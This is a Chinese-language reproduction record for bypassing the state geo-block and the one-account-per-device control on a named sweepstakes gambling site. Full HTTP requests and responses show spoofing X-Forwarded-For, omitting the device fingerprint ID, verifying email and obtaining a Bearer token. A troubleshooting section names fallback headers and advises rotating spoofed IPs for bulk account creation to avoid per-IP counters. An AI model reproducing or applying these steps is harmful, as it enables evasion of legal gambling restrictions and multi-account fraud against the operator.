# dinerosweeps 玩家注册/登录 GEO 封锁 + 一设备一号 双绕过（复现记录）

## 0. 结论
- 地域封锁（GeoIP）判定源 IP 取自可伪造的 `X-Forwarded-For` → 任意美国 IP 穿透。
- 注册接口未真正校验 FingerprintJS Pro 的 `fingerprintRequestId` → 省略该字段照样建号（一设备一号形同虚设）。
- 全链：注册 → 邮箱验证 → 3 小时 Bearer → 访问全部玩家鉴权接口。

## 1. 前置
- 一次性收信邮箱（mail.tm 实测可收验证邮件）。
- 不需要真实美国出口 IP，不需要既有账号/凭据，不需要真实 fingerprintRequestId。
- 请求统一带 `Origin: https://dinerosweeps.com`；本机有代理时 `curl --noproxy '*'`。

## 2. 基线：GEO 门禁在位
```http
POST /api/v1/user/sign-up HTTP/2
Host: api.dinerosweeps.com
Content-Type: application/json
Origin: https://dinerosweeps.com

{"firstName":"James","lastName":"Miller","email":"probe@example.com","password":"Test1234!Aa","dob":"1992-04-12","terms":true}
```
```http
HTTP/2 406
{"data":{},"errors":[{"name":"GeoBlockedLocation","message":"Access to this service is restricted in your geographical region...","code":3051}]}
```
受限州含 CA / NY / NJ / WA 等 11 州。

## 3. 穿透 GEO 并建号（注意：不带 fingerprintRequestId）
```http
POST /api/v1/user/sign-up HTTP/2
Host: api.dinerosweeps.com
Content-Type: application/json
Origin: https://dinerosweeps.com
X-Forwarded-For: 73.22.11.9

{"firstName":"James","lastName":"Miller","email":"<YOUR_TEMP_MAILBOX>","password":"<YOUR_PASSWORD>","dob":"1992-04-12","terms":true}
```
```http
HTTP/2 200
{"data":{"status":"PENDING_VERIFICATION","email":"<YOUR_TEMP_MAILBOX>","redirectPath":"/","user":{"userId":14,"firstName":"James","lastName":"Miller"}},"errors":[]}
```
判读：userId 连续自增（实测 13 → 14）证明是真实落库；body 中完全没有 `fingerprintRequestId` 仍然成功 ⇒ 一设备一号未被服务端强制。

## 4. 邮箱验证换 Bearer
验证邮件里的链接形如 `/check-email?emailToken=<JWT>`，取出 JWT：
```http
POST /api/v1/user/verify-email HTTP/2
Host: api.dinerosweeps.com
Content-Type: application/json
Origin: https://dinerosweeps.com
X-Forwarded-For: 73.22.11.9

{"emailToken":"<邮件里的 JWT>"}
```
```http
HTTP/2 200
{"data":{"success":true,"status":"VERIFIED","accessToken":"<JWT exp-iat=10800s>","user":{"userId":14,"isEmailVerified":true}}}
```

## 5. 会话可用性自证
```http
GET /api/v1/user HTTP/2
Host: api.dinerosweeps.com
Authorization: Bearer <accessToken>
```
```http
HTTP/2 200
{"data":{"userId":14,"email":"<YOUR_TEMP_MAILBOX>","isEmailVerified":true,"stateCode":null,"machineId":null,"scCoin":2,"gcCoin":10000,...}}
```
`stateCode` / `machineId` 均为 null ⇒ 地域归属与设备绑定都没有真正写入，与第 3 步结论一致。
拿到 Bearer 后可继续访问提现限额、通道配置、收款账户列表等玩家鉴权接口。

## 6. 复现坑位
- 仍 406：该边缘不信任 `X-Forwarded-For`（被 CDN 覆盖或剥离）→ 试 `X-Real-IP` / `CF-Connecting-IP`，或按源站直连。
- 401/403：缺 `Origin`（部分边缘校验）；或 token 过了 3 小时有效期。
- 注册 200 但 userId 不增：可能是幂等/重复邮箱，换邮箱重试。
- 批量建号时建议每个账号换一个 XFF 值，规避同 IP 维度的隐藏计数。
